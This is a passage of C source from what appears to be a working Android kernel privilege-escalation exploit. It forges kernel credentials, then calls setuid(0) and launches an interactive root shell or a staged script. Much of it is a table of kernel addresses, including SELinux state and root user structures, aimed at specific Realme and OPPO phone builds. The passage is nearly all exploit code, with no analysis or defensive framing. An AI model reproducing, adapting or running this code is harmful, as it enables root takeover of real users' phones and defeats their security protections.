                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static int wait_child_main(const char *mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    pin(g_cpu);
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
    {
        if (!strcmp(mode, "fake"))
            hold_forever("fake cred child lost wake pipe");
        _exit(131);
    }
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d mode=%s\n", rep.uid, rep.euid, mode);

    if (!strcmp(mode, "fake"))
    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};
        pid_t w;
        int st = 0;

        /* This process carries the fake in-page cred. Keep it alive and
         * out of the launcher's process group so normal termination
         * signals cannot make exit_creds() put/free that cred through
         * the wrong cache. */
        (void)setsid();
        ignore_term_signals();
        logf("[fake] parent uid=%d euid=%d; forking worker\n",
             rep.uid, rep.euid);
        w = fork();
        if (w == 0)
        {
            char *const av[] = {(char *)"sh",
                                (char *)"/data/local/tmp/.rr/stage.sh", NULL};
            long sg, su;
            uid_t ru = 0, eu = 0, suid = 0;
            int se;

            signal(SIGHUP, SIG_DFL);
            signal(SIGTERM, SIG_DFL);
            signal(SIGINT, SIG_DFL);
            errno = 0;
            sg = syscall(SYS_setresgid, 0, 0, 0);
            se = errno;
            logf("[fake] worker setresgid(0)=%ld errno=%d\n", sg, se);
            errno = 0;
            su = syscall(SYS_setuid, 0);
            se = errno;
            getresuid(&ru, &eu, &suid);
            rep.setuid_ret = (int)su;
            rep.setuid_errno = se;
            rep.ruid = (int)ru;
            rep.reuid = (int)eu;
            rep.rsuid = (int)suid;
            (void)write(4, &rep, sizeof(rep));
            close(4);
            logf("[fake] worker setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid,
                 rep.rsuid);
            if (su != 0)
                _exit(4);
            execve("/system/bin/sh", av, envp);
            _exit(127);
        }
        if (w < 0)
        {
            rep.setuid_ret = -1;
            rep.setuid_errno = errno;
            (void)write(4, &rep, sizeof(rep));
        }
        close(4);
        if (w > 0)
            waitpid(w, &st, 0);
        logf("[fake] worker exit=%#x\n", st);
        /* Never exit after the fake task->cred is installed: exit_creds()
         * would drop usage to zero and free this non-cred_jar pointer. */
        hold_forever("fake cred child holding fake task cred");
    }

    if (rep.uid != 0 && rep.euid != 0)
    {
        rep.setuid_ret = -1;
        (void)write(4, &rep, sizeof(rep));
        close(4);
        logf("[-] child uid=%d euid=%d: cred writes did not land\n",
             rep.uid, rep.euid);
        _exit(3);
    }

    errno = 0;
    {
        long sg = syscall(SYS_setresgid, 0, 0, 0);

        logf("[child] setresgid(0)=%ld errno=%d\n", sg, errno);
    }
    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0 || rep.reuid != 0)
    {
        logf("[-] setuid(0) failed; not running a shell\n");
        _exit(4);
    }

    {
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
            (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
            NULL};

        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; echo ROOT_SHELL_OK; exec sh -i",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/*
 * Profiles known to this binary. Pinned profiles are matched first.
 * Verify new profiles with target, probe and leak before fake.
 */
static const struct target_profile profile_gt6t_1320 = {
    "gt6t-1320",
    "6.1.157-android14-11-o-g81a959b30460",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa28ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa28ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e824ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x04e984ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};
/*
 * Realme GT6 (RMX3851) build 1310 - Linux 6.1.157-android14-11-o-gb97151f644be.
 * Values match gt6t-1320 except the release string. Pre-fix at +0x5ec.
 */
static const struct target_profile profile_gt6_1310 = {
    "gt6-1310",
    "6.1.157-android14-11-o-gb97151f644be",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa28ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa28ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e824ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, see above)         */
    0x04e984ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT6 (RMX3851) Android 17 build 17.0.1.200 -
 *   Linux 6.1.157-android14-11-o-gfa18a61ca1b1.
 * Pre-fix at +0x5fc.
 */
static const struct target_profile profile_gt6_1701 = {
    "gt6-1701",
    "6.1.157-android14-11-o-gfa18a61ca1b1",
    4096UL, 12, 1, 8192UL,
    0xffffffc00844bc68ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x04bc68ULL,            /* timer_site_low21                        */
    0xffffffc00a29bda0ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2c8ULL,  /* panic_on_warn_static                    */
    0x1ec5ccULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x1ec72cULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 Pro (RMX5032) build 1310 -
 *   Linux 6.1.157-android14-11-o-ga6a5f9ef684f.
 * Values match gt6-1310 except the release string. Pre-fix at +0x5ec.
 */
static const struct target_profile profile_p3pro_1310 = {
    "p3pro-1310",
    "6.1.157-android14-11-o-ga6a5f9ef684f",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa28ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa28ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e824ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, see gt6-1310)      */
    0x04e984ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P4 (RMX5110) Android 16 build 1300 -
 *   Linux 6.1.157-android14-11-o-g27a80b5f4580.
 * Pre-fix at +0x6bc.
 */
static const struct target_profile profile_p4_1300 = {
    "p4-1300",
    "6.1.157-android14-11-o-g27a80b5f4580",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859c1dcULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19c1dcULL,            /* timer_site_low21                        */
    0xffffffc00a27d0a8ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cdf7cULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1ce0dcULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P4 (RMX5110) Android 17 build 17.0.0.100 (EX01C30P01) -
 *   Linux 6.1.157-android14-11-o-ga11e33d2fead.
 * Pre-fix at +0x6ac.
 */
static const struct target_profile profile_p4_1700 = {
    "p4-1700",
    "6.1.157-android14-11-o-ga11e33d2fead",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859ab50ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19ab50ULL,            /* timer_site_low21                        */
    0xffffffc00a27cf28ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cbfacULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1cc10cULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 Ultra (Android 16) -
 *   Linux 6.1.157-android14-11-o-gb2e0d6cd47c6.
 * Values match p4-1300 except the release string. Pre-fix at +0x6bc.
 */
static const struct target_profile profile_p3ultra_1310 = {
    "p3ultra-1310",
    "6.1.157-android14-11-o-gb2e0d6cd47c6",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859c1dcULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19c1dcULL,            /* timer_site_low21                        */
    0xffffffc00a27d0a8ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cdf7cULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1ce0dcULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 (RMX5070) build 1310 -
 *   Linux 6.1.157-android14-11-o-g8efbdb60faf9.
 * Values match gt6-1310 except the release string. Pre-fix at +0x5ec.
 */
static const struct target_profile profile_p3_1310 = {
    "p3-1310",
    "6.1.157-android14-11-o-g8efbdb60faf9",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa28ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa28ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e824ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x04e984ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 Pro build 1300 - Linux 6.1.157-android14-11-o-g00d81d97d759.
 * Device-pinned copy of gt6t-1310 for the P3 Pro label.
 */
static const struct target_profile profile_p3pro_1300 = {
    "p3pro-1300",
    "6.1.157-android14-11-o-g00d81d97d759",
    4096UL, 12, 1, 8192UL,
    0xffffffc00842aa24ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x02aa24ULL,            /* timer_site_low21                        */
    0xffffffc00a29d320ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2ccULL,  /* panic_on_warn_static                    */
    0x04e818ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x04e978ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    "RE6079",               /* device_match: RMX5032xx (P3 Pro) prefix */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT7 (RMX5061) Android 16 -
 *   Linux 6.1.157-android14-11-o-g78d995d4a8ab.
 * Same GKI layout as p4-1300; copy_process and task alloc site differ.
 * Pre-fix at +0x6bc.
 */
static const struct target_profile profile_gt7_a16 = {
    "gt7-a16",
    "6.1.157-android14-11-o-g78d995d4a8ab",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859c1dcULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19c1dcULL,            /* timer_site_low21                        */
    0xffffffc00a27d0a8ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cdd2cULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1cde8cULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 Ultra (RMX5030) build 17.0.1.201 -
 *   Linux 6.1.172-android14-11-o-gf87ad508a2ff.
 * 6.1.172 moved the data statics. Pre-fix at +0x69c.
 */
static const struct target_profile profile_p3ultra_1702 = {
    "p3ultra-1702",
    "6.1.172-android14-11-o-gf87ad508a2ff",
    4096UL, 12, 1, 8192UL,
    0xffffffc0085b0548ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x1b0548ULL,            /* timer_site_low21                        */
    0xffffffc00a28f350ULL,  /* selinux_state_static                    */
    0xffffffc00a03b0ccULL,  /* panic_on_warn_static                    */
    0x1c38a4ULL,            /* copy_process_low21                      */
    0xffffffc00a060b80ULL,  /* root_user_static                        */
    0xffffffc00a0608f0ULL,  /* init_user_ns_static                     */
    0xffffffc00a062408ULL,  /* init_ucounts_static                     */
    0xffffffc00a061ea0ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1c3a04ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * OPPO Reno13 5G (CPH2689) ColorOS 16 build 16.0.5.1301 -
 *   Linux 6.1.157-android14-11-o-gbf9fbdc161f1.
 * Values match p3ultra-1310 except the release string. Pre-fix at +0x6bc.
 */
static const struct target_profile profile_reno13_cos16 = {
    "reno13-cos16",
    "6.1.157-android14-11-o-gbf9fbdc161f1",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859c1dcULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19c1dcULL,            /* timer_site_low21                        */
    0xffffffc00a27d0a8ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cdf7cULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened for VA39 direct map) */
    0x1ce0dcULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * OPPO Reno13 5G (CPH2689) build 17.0.1.210 -
 *   Linux 6.1.172-android14-11-o-gf87ad508a2ff.
 * Device-pinned copy of p3ultra-1702. Pre-fix at +0x69c.
 */
static const struct target_profile profile_reno13_1701 = {
    "reno13-1701",
    "6.1.172-android14-11-o-gf87ad508a2ff",
    4096UL, 12, 1, 8192UL,
    0xffffffc0085b0548ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x1b0548ULL,            /* timer_site_low21                        */
    0xffffffc00a28f350ULL,  /* selinux_state_static                    */
    0xffffffc00a03b0ccULL,  /* panic_on_warn_static                    */
    0x1c38a4ULL,            /* copy_process_low21                      */
    0xffffffc00a060b80ULL,  /* root_user_static                        */
    0xffffffc00a0608f0ULL,  /* init_user_ns_static                     */
    0xffffffc00a062408ULL,  /* init_ucounts_static                     */
    0xffffffc00a061ea0ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1c3a04ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    "CPH2689",              /* device_match: Reno13 5G model prefix    */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme P3 (RMX5070) build 17.0.1.201 -
 *   Linux 6.1.157-android14-11-o-g459d796344bf.
 * Same layout as gt6-1701; timer/copy/task sites differ. Pre-fix at +0x5fc.
 */
static const struct target_profile profile_p3_1701 = {
    "p3-1701",
    "6.1.157-android14-11-o-g459d796344bf",
    4096UL, 12, 1, 8192UL,
    0xffffffc00844bcacULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x04bcacULL,            /* timer_site_low21                        */
    0xffffffc00a29bda0ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2c8ULL,  /* panic_on_warn_static                    */
    0x1ec554ULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x1ec6b4ULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT7 (RMX5061) build 17.0.2.300 -
 *   Linux 6.1.172-android14-11-o-gda8dce8b8555.
 * Statics match p3ultra-1702; timer/copy/task sites differ. Pre-fix at +0x69c.
 */
static const struct target_profile profile_gt7_1702 = {
    "gt7-1702",
    "6.1.172-android14-11-o-gda8dce8b8555",
    4096UL, 12, 1, 8192UL,
    0xffffffc0085b0d48ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x1b0d48ULL,            /* timer_site_low21                        */
    0xffffffc00a28f350ULL,  /* selinux_state_static                    */
    0xffffffc00a03b0ccULL,  /* panic_on_warn_static                    */
    0x1c3cdcULL,            /* copy_process_low21                      */
    0xffffffc00a060b80ULL,  /* root_user_static                        */
    0xffffffc00a0608f0ULL,  /* init_user_ns_static                     */
    0xffffffc00a062408ULL,  /* init_ucounts_static                     */
    0xffffffc00a061ea0ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1c3e3cULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * OPPO Reno14 5G (CPH2737) ColorOS 17 -
 *   Linux 6.1.157-android14-11-o-gad1c2d96acb2.
 * Same GKI family as p4-1300; selinux_state and sites differ. Pre-fix at +0x6ac.
 */
static const struct target_profile profile_reno14_cos17 = {
    "reno14-cos17",
    "6.1.157-android14-11-o-gad1c2d96acb2",
    4096UL, 12, 1, 8192UL,
    0xffffffc00859ab50ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x19ab50ULL,            /* timer_site_low21                        */
    0xffffffc00a27cf28ULL,  /* selinux_state_static                    */
    0xffffffc00a02b2c8ULL,  /* panic_on_warn_static                    */
    0x1cbf9cULL,            /* copy_process_low21                      */
    0xffffffc00a050d40ULL,  /* root_user_static                        */
    0xffffffc00a050ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0525c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a052060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffffffffffffULL,  /* linear_max (widened, VA_BITS=39)        */
    0x1cc0fcULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    NULL,                   /* device_match: any device                */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * OPPO K13 (CPH2729) build 17.0.1.200 -
 *   Linux 6.1.157-android14-11-o-gfa18a61ca1b1.
 * Device-pinned copy of gt6-1701.
 */
static const struct target_profile profile_k13_1701 = {
    "k13-1701",
    "6.1.157-android14-11-o-gfa18a61ca1b1",
    4096UL, 12, 1, 8192UL,
    0xffffffc00844bc68ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x04bc68ULL,            /* timer_site_low21                        */
    0xffffffc00a29bda0ULL,  /* selinux_state_static                    */
    0xffffffc00a04b2c8ULL,  /* panic_on_warn_static                    */
    0x1ec5ccULL,            /* copy_process_low21                      */
    0xffffffc00a070d40ULL,  /* root_user_static                        */
    0xffffffc00a070ab0ULL,  /* init_user_ns_static                     */
    0xffffffc00a0725c8ULL,  /* init_ucounts_static                     */
    0xffffffc00a072060ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0x1ec72cULL,            /* task_alloc_site_low21: copy_process+0x160 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_1,
    "CPH2729",              /* device_match: K13 ro.product.model prefix */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * OPPO K13 Turbo (CPH2761) Android 17 -
 *   Linux 6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k.
 * Pre-fix at +0x424.
 */
static const struct target_profile profile_k13t_1701 = {
    "k13t-1701",
    "6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k",
    4096UL, 12, 1, 8192UL,
    0xffffffc080195d48ULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x195d48ULL,            /* timer_site_low21                        */
    0xffffffc08236a2e0ULL,  /* selinux_state_static                    */
    0xffffffc08211ae0cULL,  /* panic_on_warn_static                    */
    0xab7fcULL,             /* copy_process_low21                      */
    0xffffffc08213f1e0ULL,  /* root_user_static                        */
    0xffffffc08213ef50ULL,  /* init_user_ns_static                     */
    0xffffffc082140cb0ULL,  /* init_ucounts_static                     */
    0xffffffc082140740ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0xab93cULL,             /* task_alloc_site_low21: copy_process+0x140 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_6,
    "CPH2761",              /* device_match: K13 Turbo model prefix    */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT 7 Pro (RMX5011) Android 17 -
 *   Linux 6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k.
 * Same 6.6 layout as k13t-1701; timer site differs. Pre-fix at +0x424.
 */
static const struct target_profile profile_gt7pro_1701 = {
    "gt7pro-1701",
    "6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k",
    4096UL, 12, 1, 8192UL,
    0xffffffc080195d6cULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x195d6cULL,            /* timer_site_low21                        */
    0xffffffc08236a2e0ULL,  /* selinux_state_static                    */
    0xffffffc08211ae0cULL,  /* panic_on_warn_static                    */
    0xab7fcULL,             /* copy_process_low21                      */
    0xffffffc08213f1e0ULL,  /* root_user_static                        */
    0xffffffc08213ef50ULL,  /* init_user_ns_static                     */
    0xffffffc082140cb0ULL,  /* init_ucounts_static                     */
    0xffffffc082140740ULL,  /* init_groups_static                      */
    0xffffff0000000000ULL,  /* linear_min                              */
    0xffffffc000000000ULL,  /* linear_max                              */
    0xab93cULL,             /* task_alloc_site_low21: copy_process+0x140 */
    0x12c0ULL,              /* task_alloc_bytes (fallback only)        */
    LAYOUT_6_6,
    "RMX5011",              /* device_match: GT 7 Pro model prefix     */
    0U, 0U, 0U,             /* k_itimer_it_off, trace offsets: 0 = defaults */
};

/*
 * Realme GT 7T (RMX5085) Android 17 -
 *   Linux 6.6.118-android15-8-g443a198f58bf-ab16467009-4k.
 * Values match gt7pro-1701 except the release string.
 */
static const struct target_profile profile_gt7t_1701 = {
    "gt7t-1701",
    "6.6.118-android15-8-g443a198f58bf-ab16467009-4k",
    4096UL, 12, 1, 8192UL,
    0xffffffc080195d6cULL,  /* static_timer_site: do_timer_create+0xa8 */
    0x195d6cULL,            /* timer_site_low21                        */
    0xffffffc08236a2e0ULL,  /* selinux_state_static                    */
    0xffffffc08211ae0cULL,  /* panic_on_warn_static                    */
